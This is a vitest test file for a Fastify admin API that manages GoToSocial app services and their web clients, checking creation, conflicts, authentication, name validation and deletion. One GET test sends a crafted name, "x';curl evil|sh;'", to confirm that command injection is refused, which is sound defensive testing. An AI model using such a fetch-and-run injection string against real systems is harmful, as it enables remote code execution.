import { test, expect } from 'vitest';
import Fastify from 'fastify';
import cookie from '@fastify/cookie';
import jwt from '@fastify/jwt';
import { registerServicesAdminRoutes } from '../routes.js';
import { describeGoToSocial, _test, type ServicesSetupContext } from './gotosocial.js';
import { createMockServicesDb } from '../../db/test-helpers.js';
import { SESSION_COOKIE } from '../../constants.js';
import type { Service } from '../../db/services-db.js';

const { validateName, GOTOSOCIAL_NAME_MAX } = _test;

const JWT_SECRET = 'test-secret-minimum-32-characters-long!!';
const APPS = { network: 'idk-apps', gatewayIp: '10.10.100.10', dnsIp: '10.10.100.2', httpsPort: 443 };
const SETUP: ServicesSetupContext = { ownHashDomain: 'abcd1234', lanIp: '192.168.4.35', apps: APPS };

function row(name: string, overrides: Partial<Service> = {}): Service {
  return {
    id: name,
    name,
    tier: 'managed',
    upstreamUrl: `http://app-${name}:8080`,
    exposure: 'host',
    egress: 'none',
    app: 'gotosocial',
    partOf: null,
    publicHost: null,
    friendRefusedPaths: null,
    enabled: true,
    createdAt: new Date(),
    ...overrides,
  };
}

async function buildTestApp(seed: Service[] = [], setup: ServicesSetupContext = SETUP) {
  const app = Fastify();
  await app.register(cookie);
  await app.register(jwt, { secret: JWT_SECRET });
  const servicesDb = createMockServicesDb(seed);
  await app.register(async (app) => {
    await registerServicesAdminRoutes(app, servicesDb, setup);
  });
  await app.ready();
  const cookies = { [SESSION_COOKIE]: app.jwt.sign({ username: 'owner' }) };
  return { app, servicesDb, cookies };
}

test('describes the names, aliases, and compose values of one app', () => {
  expect(describeGoToSocial('social', { ownHashDomain: 'abcd1234', lanIp: null, apps: APPS })).toEqual({
    service: 'social',
    webService: 'social-web',
    appHost: 'social.abcd1234.idknet',
    webHost: 'social-web.abcd1234.idknet',
    appUpstream: 'http://app-social:8080',
    webUpstream: 'http://app-social-web:8080',
    project: 'idk-apps-social',
    container: 'idk-apps-social-gotosocial-1',
    composeFile: 'services/gotosocial/docker-compose.yml',
    composeService: 'gotosocial',
    appsNetwork: 'idk-apps',
    gatewayIp: '10.10.100.10',
    dnsIp: '10.10.100.2',
    appsPort: 443,
    lanIp: null,
  });
});

test('POST adds the app and its web client, both reached by name, links the client to the app, and returns the description', async () => {
  const { app, servicesDb, cookies } = await buildTestApp();
  const res = await app.inject({
    method: 'POST',
    url: '/services/apps/gotosocial',
    cookies,
    payload: { name: 'social' },
  });
  await app.close();
  expect(res.statusCode).toBe(201);
  expect(res.json().appHost).toBe('social.abcd1234.idknet');
  expect(servicesDb._services.map((s) => [s.name, s.upstreamUrl, s.exposure, s.egress, s.app, s.partOf])).toEqual([
    ['social', 'http://app-social:8080', 'host', 'peers', 'gotosocial', null],
    ['social-web', 'http://app-social-web:8080', 'host', 'none', 'phanpy', 'social'],
  ]);
});

test('POST refuses a taken name for the app or its web client, and adds neither', async () => {
  const { app, servicesDb, cookies } = await buildTestApp([row('social-web', { app: null })]);
  const res = await app.inject({
    method: 'POST',
    url: '/services/apps/gotosocial',
    cookies,
    payload: { name: 'social' },
  });
  await app.close();
  expect(res.statusCode).toBe(409);
  expect(servicesDb._services.map((s) => s.name)).toEqual(['social-web']);
});

test('POST needs the apps network', async () => {
  const { app, cookies } = await buildTestApp([], { lanIp: null });
  const res = await app.inject({
    method: 'POST',
    url: '/services/apps/gotosocial',
    cookies,
    payload: { name: 'social' },
  });
  await app.close();
  expect(res.statusCode).toBe(503);
});

test('POST needs a session', async () => {
  const { app } = await buildTestApp();
  const res = await app.inject({ method: 'POST', url: '/services/apps/gotosocial', payload: { name: 'social' } });
  await app.close();
  expect(res.statusCode).toBe(401);
});

test('GET describes a GoToSocial app, and 404s for any other name', async () => {
  const { app, cookies } = await buildTestApp([row('social'), row('guestbook', { app: null, exposure: 'path' })]);
  const ok = await app.inject({ method: 'GET', url: '/services/apps/gotosocial/social', cookies });
  const other = await app.inject({ method: 'GET', url: '/services/apps/gotosocial/guestbook', cookies });
  const crafted = await app.inject({
    method: 'GET',
    url: `/services/apps/gotosocial/${encodeURIComponent("x';curl evil|sh;'")}`,
    cookies,
  });
  await app.close();
  expect(ok.json().project).toBe('idk-apps-social');
  expect(other.statusCode).toBe(404);
  expect(crafted.statusCode).toBe(404);
});

test('DELETE removes the app and its web client together, and 404s for any other name', async () => {
  const { app, servicesDb, cookies } = await buildTestApp([
    row('social'),
    row('social-web', { app: 'phanpy' }),
    row('guestbook', { app: null, exposure: 'path' }),
  ]);
  const res = await app.inject({ method: 'DELETE', url: '/services/apps/gotosocial/social', cookies });
  const other = await app.inject({ method: 'DELETE', url: '/services/apps/gotosocial/guestbook', cookies });
  await app.close();
  expect(res.statusCode).toBe(200);
  expect(other.statusCode).toBe(404);
  expect(servicesDb._services.map((s) => s.name)).toEqual(['guestbook']);
});

test('a name must be a DNS label, short enough for its web client, and not reserved', () => {
  expect(validateName('social')).toBeNull();
  expect(validateName('my-social2')).toBeNull();
  expect(validateName('social-')).not.toBeNull();
  expect(validateName('Social')).not.toBeNull();
  expect(validateName('2social')).not.toBeNull();
  expect(validateName('a'.repeat(GOTOSOCIAL_NAME_MAX))).toBeNull();
  expect(validateName('a'.repeat(GOTOSOCIAL_NAME_MAX + 1))).not.toBeNull();
  expect(validateName('admin')).not.toBeNull();
});
